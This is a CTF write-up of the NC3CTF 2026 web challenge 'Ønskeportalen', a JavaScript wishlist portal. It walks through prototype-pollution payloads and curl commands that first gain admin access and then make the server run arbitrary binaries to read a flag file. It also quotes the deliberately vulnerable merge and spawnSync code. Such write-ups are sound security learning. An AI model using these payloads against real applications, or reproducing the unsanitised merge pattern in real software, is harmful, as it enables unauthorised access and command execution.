---
title: "NC3CTF 2026: Ønskeportalen 1 & 2"
date: "2026-12-03"
event: "NC3CTF 2026"
category: "Web"
description: "Prototype pollution in a recursive merge function, first to become admin and then to run commands on the server."
---

## Part 1. Admin Flag

Description: 

```
Julemandens IT-nisser har endelig lanceret den nye Ønskeseddel-Portal, så alle nisser kan logge ind og gemme deres juleønsker digitalt. "Helt sikkert," forsikrer overnissen, mens han hælder ekstra gløgg i kaffen. "Kun Julemanden har adgang til kontrolrummet med gaveindpaknings-maskinen."

Systemet er splinternyt, bygget på moderne JavaScript-magi og fyldt med dejlige indstillingsmuligheder. Hvad kan der dog gå galt?
```

**English version translated by AI**

```
Santa's IT elves have finally launched the new Wishlist Portal, allowing all elves to log in and store their Christmas wishes digitally.

"Absolutely secure," assures the head elf, while pouring some extra mulled wine into his coffee. "Only Santa Claus has access to the control room containing the gift-wrapping machine."

The system is brand new, built with modern JavaScript magic and packed with delightful configuration options. What could possibly go wrong?
```


This challenge has two parts, and we have been given the source code. From the source it is clear that the first flag is located at /admin

```javascript
app.get('/admin', requireAdmin, (req, res) => {
  res.send(page('Julemandens kontrolrum', `
    <div class="card">
      <span class="pill"><span class="dot"></span>Kontrolrum · adgang bekræftet</span>
      <h2 style="margin-top:12px">${icon('shield')} Julemandens kontrolrum</h2>
      <p style="color:var(--cream-2)">Velkommen, Julemanden! Herfra styrer du den
      industrielle gaveindpaknings-maskine. Vær forsigtig — maskinen kører
      rigtige systemkommandoer. <a href="/wishlist">Tilbage til ønskesedlen</a></p>
      <p style="margin-top:12px"><span class="badge nice">Bevis på julemands-værdighed</span></p>
      <pre style="margin-top:8px">${escapeHtml(ADMIN_FLAG)}</pre>
    </div>
```

Now I had to find a way to become admin. 

While looking through the source, I found this function especially interesting, because I could control the input in the merge function:
```javascript
app.post('/api/preferences', requireLogin, (req, res) => {
  const body = req.body;
  if (!body || typeof body !== 'object' || Array.isArray(body)) {
    return res.status(400).json({ error: 'Præferencer skal være et JSON-objekt.' });
  }
  merge(req.session.user.prefs, body);
  res.json({ ok: true, prefs: req.session.user.prefs });
});
```


The merge function looked like this:

```javascript
function merge(target, source) {
  for (const key in source) {
    if (
      typeof source[key] === 'object' &&
      source[key] !== null &&
      typeof target[key] === 'object' &&
      target[key] !== null
    ) {
      merge(target[key], source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}
```

I thought of prototype pollution and found an article at `https://portswigger.net/web-security/prototype-pollution`. Reading this article I could tell that prototype pollution must be the solution, because it occurs when a JavaScript function recursively merges an object, which is exactly what the merge function did. 

From PortSwigger: `Prototype pollution vulnerabilities typically arise when a JavaScript function recursively merges an object containing user-controllable properties into an existing object, without first sanitizing the keys.`


I made a prototype pollution payload that set isAdmin = true 
```json
{"__proto__": {"isAdmin": true}}
```


```bash
marv1nh@T14s:~/nc3$ curl -X POST http://127.0.0.1:1337/api/preferences -H 'Content-Type: application/json' --data '{"__proto__": {"isAdmin": true}}' -b "connect.sid=s%3AN_jlD84RyR8hRapCPLkrhMOuqB--x4xl.WlfQW3yRF30slqY3DkuCD4YE5bjnFQ7knwzG6rm1fLo"
```

```bash
marv1nh@T14s:~/nc3$ curl http://127.0.0.1:1337/admin -b "connect.sid=s%3AN_jlD84RyR8hRapCPLkrhMOuqB--x4xl.WlfQW3yRF30slqY3DkuCD4YE5bjnFQ7knwzG6rm1fLo"
<!doctype html><html lang="da"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="description" content="Nordpol Logistik — nissernes officielle ønskeseddel-portal. Gaver leveret til tiden. Hver gang. Selv til de uartige.">
<title>Julemandens kontrolrum · Nordpol Logistik</title>
<header class="site"><div class="wrap"><nav class="nav">
<main><div class="wrap">
    <div class="card">
      <span class="pill"><span class="dot"></span>Kontrolrum · adgang bekræftet</span>
      <h2 style="margin-top:12px"><svg width="22" height="22" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 3l7 3v5c0 5-3 8-7 10-4-2-7-5-7-10V6z" fill="none" stroke="#f3d488" stroke-width="1.6"/><path d="M9 12l2 2 4-4" fill="none" stroke="#86efac" stroke-width="1.8" stroke-linecap="round"/></svg> Julemandens kontrolrum</h2>
      <p style="color:var(--cream-2)">Velkommen, Julemanden! Herfra styrer du den
      industrielle gaveindpaknings-maskine. Vær forsigtig — maskinen kører
      rigtige systemkommandoer. <a href="/wishlist">Tilbage til ønskesedlen</a></p>
      <p style="margin-top:12px"><span class="badge nice">Bevis på julemands-værdighed</span></p>
      <pre style="margin-top:8px">NC3{ADMIN_TEST}</pre>
    </div>
  </div>
</main>
```
> I have removed some of the /admin page in this writeup because it took up a lot of space

The admin panel is accessed and the flag is visible on the page!

## Part 2. Server Flag

In the admin panel there are two admin-only endpoints.

The first one is `/admin/config/set`. Here I can change properties on machineConfig by sending JSON with a path and a value:

```js
app.post('/admin/config/set', requireAdmin, (req, res) => {
  const { path: pathStr, value } = req.body || {};
  if (typeof pathStr !== 'string' || !pathStr.length) {
    return res.status(400).json({ error: 'Ugyldig sti.' });
  }
  const machineConfig = Object.create(wrapDefaults);
  machineConfig.format = { color: 'rød', paper: 'glans' };
  machineConfig.label = 'Til: ...';
  setPath(machineConfig, pathStr, value);
  res.json({ ok: true, config: machineConfig });
});
```
machineConfig is thrown away when the request is done, so changing it directly does not help me. The second endpoint is `/admin/wrap`, which makes a new object called ws and uses it to run a system command with spawnSync:

```js
app.post('/admin/wrap', requireAdmin, (req, res) => {
  const ws = Object.create(wrapDefaults);
  ws.format = 'tar.gz';
  const tool = ws.tool || 'tar';
  const args = Array.isArray(ws.toolArgs) ? ws.toolArgs : ['czf', '/tmp/gaver.tar.gz', '-C', '/app', 'wrapdata'];
  const result = spawnSync(tool, args, { cwd: '/tmp', timeout: 5000, encoding: 'utf8' });
  res.type('text/plain').send(
    `exit: ${result.status}\nstdout:\n${result.stdout || ''}\nstderr:\n${result.stderr || ''}\n`
  );
});
```
`ws.tool` decides which binary is run on the server

`ws.toolArgs` decides which arguments are passed to the tool

The default tool is `tar` and the default arguments are `['czf', '/tmp/gaver.tar.gz', '-C', '/app', 'wrapdata']`

machineConfig and ws are two different objects, but they are both made with `Object.create(wrapDefaults)`. This means that they have the same prototype, so if I can change wrapDefaults, ws will also be changed.


setPath() does not block `__proto__`, so I can use prototype pollution again. This time I use it to set tool on wrapDefaults:

```json
{
  "path":"__proto__.tool",
  "value":"cat"
}
```

I can do the same with toolArgs. It has to be an array, because the server checks for that and uses the default arguments otherwise:
```json
{
  "path":"__proto__.toolArgs",
  "value":["/flag_server.txt"]
}
```

Final payload: 

```bash
curl -X POST http://127.0.0.1:1337/admin/config/set -H 'Content-Type: application/json' -d '{"path":"__proto__.tool", "value":"cat"}' -b SESSION

{"ok":true,"config":{"format":{"color":"rød","paper":"glans"},"label":"Til: ..."}}
```

```bash
curl -X POST http://127.0.0.1:1337/admin/config/set -H 'Content-Type: application/json' -d '{"path":"__proto__.toolArgs", "value":["/flag_server.txt"]}' -b SESSION

{"ok":true,"config":{"format":{"color":"rød","paper":"glans"},"label":"Til: ..."}}
```

```bash
marv1nh@T14s:~/nc3/web_onskeseddel-portalen$ curl -X POST http://127.0.0.1:1337/admin/wrap -H 'Content-Type: application/json' -b SESSION
exit: 0
stdout:
NC3{SERVER_TEST}

stderr:
```

> Note: This writeup is based on the local version of the challenge, which is also why the flags do not match the real flags.